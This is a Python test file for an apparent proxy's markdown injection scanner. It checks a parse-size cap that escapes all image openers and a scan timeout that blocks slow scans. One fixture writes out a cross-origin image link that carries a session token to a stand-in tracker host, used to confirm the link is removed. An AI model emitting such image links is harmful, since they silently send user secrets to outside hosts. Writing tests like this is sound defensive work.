"""OD-10: bound the scan in size (parse cap) and in wall-clock time.

QA finding (MEDIUM): _scan_in_executor had no wall-clock bound and the
CommonMark parse ran on documents up to 1 MB (worst case ~3.9 s on the Mac,
est. 8-12 s on a small VPS). OD-10 sets the parse cap to 250 KB (fail closed above it:
image openers escaped) and wraps the scan in a 5 s timeout that blocks with a
constant header.
"""

import threading
import time

import pytest
from markdown_it import MarkdownIt

from app import injection as inj
from tests.conftest import CLEAN_PAGE, html_response, markdown_response

URL = "https://a.tld/x"

_PROSE = (
    "The field season ran from early June until the first frost, and the "
    "survey team logged weather, soil moisture and plant cover every day.\n\n"
)


def _big_markdown(image_line: str, size: int) -> str:
    filler = _PROSE * (size // len(_PROSE) + 1)
    return "# Field notes\n\n" + image_line + "\n\n" + filler


def _image_srcs(markdown: str) -> list[str]:
    srcs = []
    for tok in MarkdownIt("commonmark").parse(markdown):
        for child in tok.children or []:
            if child.type == "image":
                srcs.append(child.attrGet("src"))
    return srcs


# ---------------------------------------------------------------- parse cap


def test_parse_cap_default_is_250kb():
    assert inj.DEFAULT_PARSE_MAX_CHARS == 250_000
    assert inj._PARSE_MAX_CHARS == 250_000


def test_parse_cap_env_override(app_factory):
    main, _ = app_factory(INJECTION_PARSE_MAX_CHARS="123456")
    assert main.INJECTION_PARSE_MAX_CHARS == 123456


def test_parse_cap_env_default(app_factory):
    main, _ = app_factory(INJECTION_PARSE_MAX_CHARS=None)
    assert main.INJECTION_PARSE_MAX_CHARS == 250_000


def test_over_cap_document_fails_closed_even_for_same_origin_image():
    """Above the cap nothing is parsed, so every image opener is escaped —
    including one that would be allowed under the cap. That proves the cap,
    not the regex pass, did the work."""
    md = _big_markdown("![ok](https://a.tld/ok.png)", 260_000)
    under, _, _, _ = inj.defang(md, "a.tld", parse_max_chars=len(md) + 1)
    assert _image_srcs(under) == ["https://a.tld/ok.png"]
    over, changed, _, _ = inj.defang(md, "a.tld")
    assert _image_srcs(over) == []
    assert "![" not in over
    assert changed >= 1


def test_parse_max_chars_threads_through_scan_and_defang():
    md = _big_markdown("![ok](https://a.tld/ok.png)", 10_000)
    _, out = inj.scan_and_defang(None, md, page_host="a.tld", mode="path",
                                 trusted=False, parse_max_chars=1_000)
    assert _image_srcs(out) == []
    _, out = inj.scan_and_defang(None, md, page_host="a.tld", mode="path",
                                 trusted=False, parse_max_chars=1_000_000)
    assert _image_srcs(out) == ["https://a.tld/ok.png"]


def test_page_over_250kb_with_cross_origin_image_renders_no_image(app_factory, mock_origin):
    md = _big_markdown("![pixel](https://tracker.evil.tld/p.png?d=SESSIONTOKEN)", 260_000)
    assert len(md) > 250_000
    mock_origin.get(URL).mock(return_value=markdown_response(md))
    _, client = app_factory()
    resp = client.get(f"/{URL}")
    assert resp.status_code == 200
    assert _image_srcs(resp.text) == []
    assert "tracker.evil.tld" not in resp.text


# ------------------------------------------------------------ scan timeout


def test_scan_timeout_env_default(app_factory):
    main, _ = app_factory(INJECTION_SCAN_TIMEOUT=None)
    assert main.INJECTION_SCAN_TIMEOUT == 5.0


def test_scan_timeout_env_override(app_factory):
    main, _ = app_factory(INJECTION_SCAN_TIMEOUT="2.5")
    assert main.INJECTION_SCAN_TIMEOUT == 2.5


def test_slow_scan_blocks_with_scan_timeout_header(app_factory, mock_origin,
                                                   monkeypatch, inj_caplog):
    mock_origin.get(URL).mock(return_value=html_response(CLEAN_PAGE))
    main, client = app_factory(INJECTION_SCAN_TIMEOUT="0.3")
    release = threading.Event()

    def _slow(*args, **kwargs):
        release.wait(10)
        raise AssertionError("worker released after the response was sent")

    monkeypatch.setattr(main.inj, "scan_and_defang", _slow)
    try:
        start = time.monotonic()
        resp = client.get(f"/{URL}")
        elapsed = time.monotonic() - start
    finally:
        release.set()
    assert resp.status_code == 403
    assert resp.content == b""
    assert resp.headers["X-Injection-Blocked"] == "scan_timeout"
    assert resp.headers["X-Injection-Detection"] == "on"
    assert elapsed < 3.0
    assert "reason=scan_timeout" in inj_caplog.text
    assert "verdict=block" in inj_caplog.text
    assert "Example Domain" not in inj_caplog.text
    stats = client.get("/stats").json()
    assert stats["injection_blocked"] >= 1
    assert stats["errors"] == 0


def test_timed_out_result_is_not_cached(app_factory, mock_origin, monkeypatch):
    mock_origin.get(URL).mock(return_value=html_response(CLEAN_PAGE))
    main, client = app_factory(INJECTION_SCAN_TIMEOUT="0.2")
    real = main.inj.scan_and_defang
    release = threading.Event()

    def _slow(*args, **kwargs):
        release.wait(10)
        return real(*args, **kwargs)

    monkeypatch.setattr(main.inj, "scan_and_defang", _slow)
    try:
        assert client.get(f"/{URL}").status_code == 403
    finally:
        release.set()
    monkeypatch.setattr(main.inj, "scan_and_defang", real)
    resp = client.get(f"/{URL}")
    assert resp.status_code == 200
    assert resp.headers.get("X-Cache") == "MISS"


def test_normal_request_unaffected_by_timeout(app_factory, mock_origin):
    mock_origin.get(URL).mock(return_value=html_response(CLEAN_PAGE))
    _, client = app_factory()
    resp = client.get(f"/{URL}")
    assert resp.status_code == 200
    assert "X-Injection-Blocked" not in resp.headers
    assert "Example Domain" in resp.text


@pytest.mark.parametrize("env,expected", [
    ({}, (250_000, 5.0)),
    ({"INJECTION_PARSE_MAX_CHARS": "100000", "INJECTION_SCAN_TIMEOUT": "2"}, (100_000, 2.0)),
])
def test_health_shows_scan_bounds(app_factory, env, expected):
    _, client = app_factory(**{"INJECTION_PARSE_MAX_CHARS": None,
                               "INJECTION_SCAN_TIMEOUT": None, **env})
    body = client.get("/health").json()
    assert (body["parse_max_chars"], body["scan_timeout"]) == expected
